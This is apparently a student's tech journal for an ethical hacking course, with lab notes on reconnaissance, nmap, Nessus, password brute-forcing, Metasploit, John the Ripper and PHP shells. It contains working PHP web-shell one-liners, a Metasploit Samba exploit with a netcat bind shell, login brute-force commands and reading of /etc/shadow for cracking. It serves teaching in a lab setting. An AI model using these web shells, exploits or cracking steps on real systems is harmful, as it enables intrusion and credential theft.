# Table of Contents
 - [Module 1 - Passive Recon](https://github.com/alex-cart/Tech-Journal-Home-Page/wiki/SEC-335-Ethical-Hacking-Tech-Journal#module-1---passive-recon)
   - [Assignment 1-2 : Passive Recon Tools](https://github.com/alex-cart/Tech-Journal-Home-Page/wiki/SEC-335-Ethical-Hacking-Tech-Journal#assignment-1-2--passive-recon-tools)
 - [Module 2 - Active Recon](https://github.com/alex-cart/Tech-Journal-Home-Page/wiki/SEC-335-Ethical-Hacking-Tech-Journal#module-2---active-recon)
   - [Lab 2-1 : NMAP Capture](https://github.com/alex-cart/Tech-Journal-Home-Page/wiki/SEC-335-Ethical-Hacking-Tech-Journal#lab-2-1--nmap-capture-and-lab-2-2--nmap-timing-and-port-options)
   - [Lab 2-2 : NMAP Timing and Port Options](https://github.com/alex-cart/Tech-Journal-Home-Page/wiki/SEC-335-Ethical-Hacking-Tech-Journal#lab-2-1--nmap-capture-and-lab-2-2--nmap-timing-and-port-options)
 - [Module 3 - Vulnerability Assessment](https://github.com/alex-cart/Tech-Journal-Home-Page/wiki/SEC-335-Ethical-Hacking-Tech-Journal#module-3---vulnerability-assessment)
   - [Lab 3-1 : NMAP Script Engine](https://github.com/alex-cart/Tech-Journal-Home-Page/wiki/SEC-335-Ethical-Hacking-Tech-Journal#lab-3-1--nmap-script-engine)
   - [Lab 3-2 : Nessus Class Activity 1](https://github.com/alex-cart/Tech-Journal-Home-Page/wiki/SEC-335-Ethical-Hacking-Tech-Journal#lab-3-2-nessus-class-activity)
 - [Module 4 - Password Guessing](https://github.com/alex-cart/Tech-Journal-Home-Page/wiki/SEC-335-Ethical-Hacking-Tech-Journal#module-4---password-guessing)
   - [Lab 4-1 : Password Guessing](https://github.com/alex-cart/Tech-Journal-Home-Page/wiki/SEC-335-Ethical-Hacking-Tech-Journal#lab-4-1--password-guessing)
 - [Module 5 - Exploit Frameworks](https://github.com/alex-cart/Tech-Journal-Home-Page/wiki/SEC-335-Ethical-Hacking-Tech-Journal/_edit#module-5---exploit-frameworks)
   - [Introduction to Metasploit](https://github.com/alex-cart/Tech-Journal-Home-Page/wiki/SEC-335-Ethical-Hacking-Tech-Journal/_edit#introduction-to-metasploit-with-msfconsole-commands-assignment-4-1)
   - [Lab 5-1 : Metasploit with MySQL](https://github.com/alex-cart/Tech-Journal-Home-Page/wiki/SEC-335-Ethical-Hacking-Tech-Journal/_edit#lab-5-1--metasploit-with-mysql)
   - [Lab 5-2 : Metasploit with Samba](https://github.com/alex-cart/Tech-Journal-Home-Page/wiki/SEC-335-Ethical-Hacking-Tech-Journal/_edit#lab-5-2--metasploit-with-samba)
 - [Module 8 - Linux Passwords and OWASP](https://github.com/alex-cart/Tech-Journal-Home-Page/wiki/SEC-335-Ethical-Hacking-Tech-Journal/_edit#module-8)
   - [Lab 8-1: John the Ripper](https://github.com/alex-cart/Tech-Journal-Home-Page/wiki/SEC-335-Ethical-Hacking-Tech-Journal/_edit#lab-8-1--john-the-ripper)
 - [Module 9 - File Inclusion and PHP Shells](https://github.com/alex-cart/Tech-Journal-Home-Page/wiki/SEC-335-Ethical-Hacking-Tech-Journal/_edit#module-9)
   - [Lab 9-1: PHP Shell](https://github.com/alex-cart/Tech-Journal-Home-Page/wiki/SEC-335-Ethical-Hacking-Tech-Journal/_edit#lab-9-1--php-shell)

# Module 1 - Passive Recon
## Assignment 1-2 : Passive Recon Tools
 + **[theHarvester](https://tools.kali.org/information-gathering/theharvester)**
   - Objective: gather emails, subdomains, hosts, employee names, open ports and banners, PGP key servers, SHODAN computer database. Understand the customer footprint on the Internet.
   - Source: [GitHub](https://github.com/laramies/theHarvester/)
```
*******************************************************************
*                                                                 *
* | |_| |__   ___    /\  /\__ _ _ ____   _____  ___| |_ ___ _ __  *
* | __| '_ \ / _ \  / /_/ / _` | '__\ \ / / _ \/ __| __/ _ \ '__| *
* | |_| | | |  __/ / __  / (_| | |   \ V /  __/\__ \ ||  __/ |    *
*  \__|_| |_|\___| \/ /_/ \__,_|_|    \_/ \___||___/\__\___|_|    *
*                                                                 *
* TheHarvester Ver. 3.0.0                                         *
* Coded by Christian Martorella                                   *
* Edge-Security Research                                          *
* cmartorella@edge-security.com                                   *
*******************************************************************
Usage: theharvester options

       -d: Domain to search or company name
       -b: data source: baidu, bing, bingapi, dogpile, google, googleCSE,
                        googleplus, google-profiles, linkedin, pgp, twitter, vhost,
                        virustotal, threatcrowd, crtsh, netcraft, yahoo, all

       -s: start in result number X (default: 0)
       -v: verify host name via dns resolution and search for virtual hosts
       -f: save the results into an HTML and XML file (both)
       -n: perform a DNS reverse query on all ranges discovered
       -c: perform a DNS brute force for the domain name
       -t: perform a DNS TLD expansion discovery
       -e: use this DNS server
       -p: port scan the detected hosts and check for Takeovers (80,443,22,21,8080)
       -l: limit the number of results to work with(bing goes from 50 to 50 results,
            google 100 to 100, and pgp doesn't use this option)
       -h: use SHODAN database to query discovered hosts

Examples:
        theharvester -d microsoft.com -l 500 -b google -h myresults.html
        theharvester -d microsoft.com -b pgp
        theharvester -d microsoft -l 200 -b linkedin
        theharvester -d apple.com -b googleCSE -l 500 -s 300
```
 + **[Metagoofil/exiftool](https://tools.kali.org/information-gathering/metagoofil)**
   - Penetration Testing Tool for gathering and extracting public documents and associated metadata. Should be able to read PDF, DOC, XLS, PPT, DOCX, PPTX, XLSX.
   - Did not work as intended
   - Source: [GitHub](https://github.com/opsdisk/metagoofil)
```
******************************************************
*     /\/\   ___| |_ __ _  __ _  ___   ___  / _(_) | *
*    /    \ / _ \ __/ _` |/ _` |/ _ \ / _ \| |_| | | *
*   / /\/\ \  __/ || (_| | (_| | (_) | (_) |  _| | | *
*   \/    \/\___|\__\__,_|\__, |\___/ \___/|_| |_|_| *
*                         |___/                      *
* Metagoofil Ver 2.2                                 *
* Christian Martorella                               *
* Edge-Security.com                                  *
* cmartorella_at_edge-security.com                   *
******************************************************

 Usage: metagoofil options

         -d: domain to search
         -t: filetype to download (pdf,doc,xls,ppt,odp,ods,docx,xlsx,pptx)
         -l: limit of results to search (default 200)
         -h: work with documents in directory (use "yes" for local analysis)
         -n: limit of files to download
         -o: working directory (location to save downloaded files)
         -f: output file

 Examples:
  metagoofil.py -d apple.com -t doc,pdf -l 200 -n 50 -o applefiles -f results.html
  metagoofil.py -h yes -o applefiles -f results.html (local dir analysis)
```
 + **DNSRecon**
   - Performs a series of reconnaissance on DNS, including checking NS records, generate MX/SOA/NS/A/AAAA/SPF/TXT DNS recods, perform SRV Record Enumeration, and more.
   - I am not going to post the -h man page, but you can use it to perform enumeration on DNS records, such as "zone transfer" reports on servers and NS's and their associated DNS records.
   - [Source](https://tools.kali.org/information-gathering/dnsrecon)
 + **Netcraft**
   - Netcraft has a lot of resources used to cross reference different technologies used by the domain entered. This includes any general "Background" information, any network information, IP delegation, SSL/TLS services, and more.
   - [Source](https://www.netcraft.com/)
 + **Any troubleshooting notes/issues**
   - Metagoofil did not work for me initially, and it gave me a 429 error (too many requests); this is likely because I was making so many requests to the website that it blocked my IP temporarily. Later on, this issue was resolved and I was able to run Metagoofil. 
     - I tried other troubleshoots to fix this issue, including using other or older versions of Metagoofil, which did not return any results either.

# Module 2 - Active Recon
## Lab 2-1 : NMAP Capture and Lab 2-2 : NMAP timing and port options
 + Simple scanning techniques:
   - **fping** -- similar to ping, but for probing hosts at a more advanced level. You can ping many targets at the same time, or from a file. Used in Lab 2-1 for finding live hosts on a network. Use `-g [NETADDR/MASK]` flag to specify a network with network address and network mask
   - [Source](https://fping.org/fping.1.html)
 + Default Scan: `nmap [server IP address]`
   - Mostly TCP Packets; a few ICMP packets
   - Scans the 1000 most common ports (including 80 -- look out for TCP handshake for HTTP)
 + TCP Connect Scan
   - Uses `-sT` to use TCP Connect() scan
   - Used when SYN scan is not an option. The difference is that TCP scan does not leave it half open, but rather sends an ACK back before RST
 + TCP FIN scan
   - Uses `-sF`
   - This scan uses primarily FIN TCP packets
 + TCP ACK scan
   - Uses `-sA`
   - Only uses ACK packets. Open and filtered ports will return RST
      - RST response: unfiltered
      - No response : filtered
      - ICMP unreachable error (type 3, code 1, 2, 3, 9, 10, 13) : filtered
 + Scan results for Lab 2-2 : **Question 1**
   - _Find 7 online hosts on 192.168.4.240/28; some may have ICMP blocked_
   - `sudo nmap -sA -T3 192.168.4.240/28`
      - `-sA` uses TCP ACK scan. It found 5 hosts (x.x.x.241, 243, 244, 246, 250)
      - same rsults using flags, `-sP`, `-PR`
   - `sudo nmap -sT -T3 192.168.4.240/28`
      - `-sT` uses TCP Connect scan. It found 4 online hosts (x.x.x.241, 243, 246, 250)
      - same results using flags, -PE
   - `sudo nmap -Pn -T3 192.168.4.240/28`
      - `-Pn` uses a "treat all hosts as online" flag, and found 6 online hosts (based on the ports that got discovered) (x.x.x.241, 242, 243, 244, 246, 250)
   - `sudo nmap -sU -T3 192.168.4.240/28`
      - `-sU` does UDP scan. It discovered 5 online hosts (x.x.x.241, 243, 244, 246, 250)
   - *At this point, I have exhausted the scan options to try, without more than 6 results, and nobody else I reached out to has had any better luck, so I want to make the assumption that there are only 6 online hosts and -Pn is the way to go*
 + Scan results for Lab 2-2 : **Question 2**
   - `-iL` lets you input a list of hosts to scan from a file. Write a file using vim that contains the IP addresses you want to scan
   - `sudo nmap -Pn -T3 -iL ~/Desktop/ip_list`
 + Scan results for Lab 2-2 : **Question 3**
   - To specify a port, use the `-p[PORT]` flag; to specify TCP vs UDP, use `-p [T/U]:[PORT]`
   - `sudo nmap -sS -T3 -p T:80 -iL ~/Desktop/ip_list`
 + Scan results for Lab 2-2 : **Question 4**
   - When I ran the command `nmap -O -T3 -iL ~/Desktop/ip_list2` (where ip_list2 contained the server IP addresses: 192.168.4.244 and 192.168.4.246), I tried two versions: one using the --osscan-limit and one without. Both yielded the same result
   - Without the OS Scan Limit flag, both servers and OS's were discovered;
     - 192.168.4.244 is running Linux 3.X|4.X
     - 192.168.4.246 is running Linux 3.X|4.X
   - With the OS Scan Limit flag, the servers that do not have "1 open and 1 closed TCP port" **do not show up** -- so a server like 192.168.4.243 did not show up with a detected OS. I ran it then without the flag, and it predicted: `Running: Linux 3.X|4.X `
   - For servers that do not have the open/closed TCP port requirements, it is less reliable to estimate completely accurately
 + Scan results for Lab 2-2 : **Question 5**
   - Flags `-sV` is used to probe open ports to determine service/version info
   - this is useful to find what services are running on given ports. For example, you may see `22/tcp   open   ssh` that indicates that port 22/TCP is open for SSH protocol

# Module 3 - Vulnerability Assessment
## Lab 3-1 : NMAP Script Engine
 + In this lab, we started using some of the more advanced capabilities of NMAP through using Nmap Scripting Engines (NSE) to do some vulnerability assessment and basic exploitation of the target system.
 + Vulnerability Assessment Script Categories:
   - [NMAP Reference](https://nmap.org/book/nse-usage.html)
   - Broadcast:
      - Discovers hosts by sending broadcast messages to the target network
      - Similar information that was pulled from default nmap scan with the addition of the MAC address of the target system
      - For Vulnerability Assessment, it might be useful to collect a list of hosts this way for further queries or analysis
      - `nmap --script=broadcast 192.168.159.130`
      - Try also: `nmap --script broadcast-listener 192.168.159.130`

   - Discovery: 
      - Discover script discovers more about the target's network and other common services running. 
      - Useful to get general information about HTTP, other network configurations, SSH configs/hostkey, enumeration/encryption info
      - `nmap --script=discovery 192.168.159.130`
   - External:
      - Scripts that cross reference pulled information with third party or external resources, such as who-is queries
      - From this information, one can pull information from DNS anti-spam and open proxy blacklists to label it under SPAM, ATTACK, or PROXY
      - `nmap --script=external 192.168.159.130`
      - Example output:
``` 
dns-blacklist:
  SPAM
     sbl.spamhaus.org - FAIL
  ATTACK
     all.bl.blocklist.de - FAIL
  PROXY
     socks.dnsbl.sorbs.net - FAIL
```
 - Vuln. Ass. cont...
   - Safe:
      - Runs scripts that are not too intrusive on the target system, such as service crashing, bandwidth use, or conducting actual exploits
      - Many of the other scripts from other categories fall under this category 
      - Used as the preliminary network discovery functionality to retrieve SSH Host keys, HTML web pages and headers/titles, other HTTP information (such as directories) which might become useful during exploitation phase. It is also useful if you don't want to create a lot of noise on the system
      - `nmap --script=safe 192.168.159.130`
   - Version:
      - Gives the versions of the services being ran on the listed ports
      - Useful to see if services are out of date or have known vulnerabilities 
      - `nmap -sV 192.168.159.130`
 + Other/Troubleshoot:
   - To run individual script:
      - `nmap [OPTIONS] --script script_name [IPADDR]
   - Sometimes individual scripts won't work if the system is not configured for it. For example, if you try to check the SSL Certificate information script (ssl-cert) on a host that does not use HTTPS/have SSL running, you will get the "default" output

## Lab 3-2 : Nessus Class Activity
 + In this lab, we ran Nessus against a target system to find vulnerabilities in the system. Nessus allows us to analyze the number of vulnerabilities, the criticality of these vulnerabilities, and insights into why the vulnerability is present and how to fix it. This is fundamental for Vulnerability Assessment.
 + Setting up Nessus scan:
   - Policies > New Scan > Advanced Scan
   - "Discovery" tab -- only modification is to uncheck Local Host Discovery so you don't need to scan your own system
   - Everything under **Port Scanning, Service Directory, and Assessment** should be okay be default
   - You might also want to disable all of the "Local Security Checks" plugin families (AIX LSC, Amazon Linux LSC, CentOS LSC, Debian LSC, F5, Fedora, etc.)
      - these only work if you can log into the server
 + Create a new scan; select the policy you just created as template
   - Note: I got a notice: "NOTICE: Nessus has detected that API access on this scanner is disabled. If you believe this is an error, please try the following: Clear browser cache and refresh the page, Contact Support"
      - So, I cleared the cache and data then it worked :^)
 + Other notes:
   - Policies:
      - BASIC: Name and Description of a Policy
      - DISCOVERY: relate to discovery and port scanning, including port ranges and methods
         - Host Discovery: information for how to find hosts, such as whether to ping or not, how to handle unresponsive hosts, what methods to use for pinging (ARP, TCP, dest. ports, UDP, ICMP), and device specification
         - Port Scanning: define how the port scanner behaves, which ports to scan. Use port ranges, how to enumerate data, which protocols to use for scanning, etc.
         - Service Discovery: settings that attempt to map each open port with the service that is being run
      - ASSESSMENT: configure how a scan identifies vulnerabilities and what vulnerabilities are detected; including identifying malware, consequences of brute force attack, vulns in a web app, etc.
      - REPORT: specifies processing and output settings
      - ADVANCED: specify more control over scan efficiency and operations of scan; debugging?

# Module 4 - Password Guessing

## Lab 4-1 : Password Guessing
 + In this lab, we tried to crack into HTTP and SSH servers using Duane, Adam, Jim Hoag, Devin, and Joe as targets. We were "given" their usernames and had to crack their passwords based on hints from their bios using password generation and cracking tools.
 + Tools Used: cewl, rsmangler, ncrack, hydra, medusa (Kali)
 + **CEWL**: Custom Word List Generator -- generates a list of words based on the text in the body of a webpage, specified by URL.
   - Useful for password cracking to find "most often occurring" words in a page
   - \*Also can create list of email addresses from mailto links
   - Useful options/flags:
      - `-m [num]` = minimum word length (default 3)
      - `-w [filename]` = write output to file
      - `-e` = include email addresses (also specify `--email_file [file]`)
 + **RSMANGLER**: mangles a word list or text file by line. Useful for generating a password list for bruteforce. *Important note:* try to keep the wordlist to <5 words to prevent too many outputs or the command from breaking.
   - Useful options/flags: (NOTE: all options are ran by default; specify one to remove it from generating)
      - `-m [num]` = --min, minimum generation length
      - `-x [num]` = --max, maximum generation length
      - `-t' = --leet , 1337 speak (otherwise `-T` does "full 1337", but it is buggy with the length)
      - Word format: `-d` - doubles word , `-c` - capitalizes word, `-l` - lowercases word, `-u` - uppercases word, `-ed` - adds "ed" to end of word, `-ing` - adds "ing" to end of word
      - Other formatting: `-C` - adds common words (admin, sys, pw, pwd), `--allow-duplicates` - allows duplicates in output list
      - `-o [file]` = --out, output results to file
      - Depending on complexity of expected password and the time you want to scan, you may want to remove some of the options, such as -ed, -ing, -d, -c, -l, -u, -t, --allow-duplicates, etc. This will decrease the number of outputs as well, so later tools to guess the password have less to process
      - Example input: `rsmangler --file filename.txt --min 9 --max 12 -c -u -l -t -a -C --allow-duplicates -o mangled_words.txt`
 + **MEDUSA**: "Parallel Network Login Auditor"; fast login brute-forcer with parallel testing against hosts, users, passwords, or services. Useful for HTTP login forms.
   - For HTTP login, Medusa is ideal
   - Important flags/options:
      - `-h [IP/hostname]` = target hostname or IP address
      - `-u [TARGET]` = target username, where TARGET is a string
      - `-p [TARGET]` = target password, where TARGET is a string
      - `-f` = stop scanning after first valid username/password is found
      - `-M` = name of module being used (ex. HTTP, SSH)
      - `-O` = output to file [optional]
      - `-H [FILE]` = alternative to `-h` to specify a file with target hostnames/IPs
      - `-U [FILE]` = alternative to `-u` to specify file with target usernames
      - `-P [FILE]` = alternative to `-p` to specify file with target passwords
   - Example input: `medusa -h 192.168.111.128 -u acartwright -P passwordslist.txt -f -M http`
 + **HYDRA**: network logon cracker for a variety of services. Similar to Medusa for password cracking parallelized, but also offers random password generation (`-x`).
   - Better for non-HTTP login cracks, such as SSH
   - Important flags/options:
      - `-l [TARGET]` = login; the username of the target
      - `-L [FILE]` = file with username logins against target
      - `-P [FILE]` = file of passwords to test against target
      - `-s [PORT]` = optional, define the port
      - `-C [FILE]` = optional, file of "login:pass" to test against target
      - `-f` = exit after first login/password crack
      - `-o [FILE]` = save output to file
   - Example input: `hydra -l alex.cartwright -P passwordfile.txt ssh://192.168.0.1`
# Module 5 - Exploit Frameworks
## Introduction to Metasploit with msfconsole commands (Assignment 4-1)
 + Install Metasploit and msfconsole 
   - `sudo service postgresql start` = starts the PostgreSQL database for Metasploit
   - `ss -ant` or `sudo service postgresql status` = to make sure PostgreSQL is enabled (look for listening port 5432 on localhost from `ss -ant` command)
   - `sudo msfdb init` = create and initialize msf database
   - `msfconsole` = launches msfconsole. Use `db_status` to make sure it is up
 + Troubleshooting!
   - If you get an issue where it says "Database not connected" after entering msfconsole, check the previous commands (`sudo service postgresql start` and `sudo msfdb init`)
   - If it still does not work, rebuild the cache using `db_rebuild_cache`
 + Basic commands within msf console
   - `msf> help` = gets general help for metasploit
   - `msf> search` = search module name and description
   - `msf> info` = display information about module
 + Workspace commands
   - `workspace` = view all workspaces
   - `workspace -a [NAME]` = create new workspace
   - `workspace -h` = get help for using workspace
   - `workspace [NAME]` = start using workspace by name
 + Scanning
   - `db_nmap [OPTIONS]` = run NMAP scan against target with options, similar to normal NMAP. Use options `-sV` or `-A` to get versions of services running on the target. This gets saved to database...
   - `hosts` = lists all host in the database. Will show IP address, MAC, name, OS Name, purpose, info, and comments
   - `services [IP ADDR]` = opens service information for host stored in DB. If you ran `-sV` or `-A` against the system initially, the "info" column will show service information and versions
   - `[OPTION] -c col1, col2` = to shorten the output of a table (such as hosts, services, etc.) by specifying columns
 + Common location for modules:
   - `/usr/share/metasploit-framework/modules/...` `/exploits...` or `/auxiliary`
## Lab 5-1 : Metasploit with MySQL
 + In this lab, we explored the capabilities of Metasploit to start exploiting vulnerable MySQL and SSH login privileges.
 + MySQL Steps:
   - Run `db_nmap` scan with `-sV` `-A` options to get information about the target. See MySQL running on 3306
   - `msf5> search mysql` = searches modules for mysql vulnerabilities... we will look at `10 auxiliarly/scanner/mysql/mysql_login ... normal ... No ... MySQL Login Utility`
      - With the name of a module, you are able to "use it" -- auxiliary modules do not require a payload but allow more than exploitation, such as scanning, fuzzing, and sniffing.
      - `use auxiliarly/scanner/mysql/mysql_login`
   - `msf5 auxiliarly(scanner/mysql/mysql_login) > info` or `options` = shows information about this module, including, when executed, the target IP/host (RHOSTS), target port (RPORTS), etc. as necessary. Info also shows acknowledgements and references, including its CVE
      - MySQL_Login Module should set `RHOSTS` `RPORT` `USERNAME` (default: root) `set USER_AS_PASS true` (and use `unset` to unset something)
   - `msf5 auxiliarly(scanner/mysql/mysql_login) > exploit` = to execute ... you should now be able to see the password if it worked! 
      - connect to MySQL db using `mysql -u root -p password -h 192.168.ip.addr`
 + SSH Steps:
   - `use auxiliarly/scanner/ssh/ssh_login` module
   - set `options` and `exploit`
   - You can now view `sessions` to see active sessions
   - To use a session listed, use the command: `sessions -i [SESSION_NUMBER]`

## Lab 5-2 : Metasploit with Samba 
 + In this lab, we exploited a common Samba vulnerability by pushing arbitrary code execution attack into an environmental field in order to gain netcat access to the target system
 + Find a SMB exploit
   - Since we are running an actual exploit, we will need to specify a **payload**
   - Run the `db_nmap` scan with versions, find ports used by Samba (139, 445). Alternatively, you can also search for module to find the version of Samba :
      - `search smb type:auxiliary` >>> `use auxiliary/scanner/smb/smb_version` ... get the version (3.0.20)
   - Search Google for exploit on 3.0.20 version of samba.... rapid7 and offensive-security have good resources
      - If you really want to be cool, you can run the commands:
         - `searchsploit samba 3.0.20` to search for known exploits/vulns with keywords "samba" and "3.0.20". Then, look at the "Path" column and get the path of the exploit
         - `cat /usr/share/exploitdb/exploits/[PATH] | grep CVE | sed -e 's/^[ \t]*//'`, such as where [PATH] is `/unix/remore/16320.rb`. This will give you the CVE of the associated exploit
   - Follow the instruction in the CVE page (`use exploit/multi/samba/usermap_script`)
      - View payloads with `show payloads`
      - `set PAYLOAD cmd/unix/bind_netcat` to set the payload, set the hosts, then exploit
   - You now have an open session of netcat on remote system :)
   - This is similar to ShellShock exploit, where we can pass arbitrary code into a header field of a SMB query; this code gets executed and opens netcat listener on target system. Very bad.

# Module 8
## Lab 8-1 : John the Ripper
 + John the Ripper [example guide](https://www.openwall.com/john/doc/EXAMPLES.shtml); [Homepage](https://www.openwall.com/john/)
 + John the Ripper is a password cracking software that can take a file(s) like /etc/passwd or /etc/shadow and try to crack them
 + Common Usages:
   - NEEDS to be with root. So, use `sudo` or go to the root user
   - `unshadow` - obtain the traditional Unix password file for shadow passwords.
      - Example: `sudo unshadow /etc/passwd /etc/shadow > passwordsfile`
   - `sudo john` - use the JTR tool
   - `sudo john passwordsfile` and it will start scanning
   - `sudo john --show passwordsfile` - will show all the outputs from the previous crack on the passwordsfile

# Module 9
## Lab 9-1 : PHP Shell
 + PHP is a language that allows scripts to run, which allows system() and exec() functions. To access it through HTTPD (web browser), you will need to place all PHP files in /var/www/html directory
 + Standard PHP scripts:
   - `<?php echo 'Hello world!'; ?>`
   - Semicolons are IMPORTANT; don't forget the ? and <> accordingly
   - Creating variables: $variable='value';
   - To send spaces, use URL encoding (`%20`). I.e. `ip%20addr`
 + Getting values from URL
   - To get values from URL, you will need `$_GET` to get a value
   - Hardcode into a variable, or input directly into function
      - `$var=$_GET['var']` --- keep the variable name and the value inside GET[] the same
      - `...system($_GET['cmd'])...` --- pulls value for cmd directly from the URL and executes it with system
   - $_POST: similar to GET, but it accepts values through POST method on HTTP request (in packet details)
 + Code execution and commands
   - `system()` = allows commands to be passed through parameters, also displays output
      - `<?php system($_GET['cmd']); ?>`
      - In browser: `192.179.1.1/phpscript.php?cmd=whoami` will interpret cmd as whoami, then execute it
   - `exec()` = calls a system command, does not provide output
      - `<?php exec('dhclient'); ?>`
 + Example codes:
   - Standard shell: `<?php system($_GET['cmd']); ?>`
   - To issue system vs exec function and command input: `<?php $_GET['__GET']($_GET['___GET']); ?>
      - Will need to issue `__GET=(system or exec)&___GET=(command)`
   - To send pings from target (using standard shell): `192.168.1.1/cmd=ping%20-c3%20192.168.1.2`
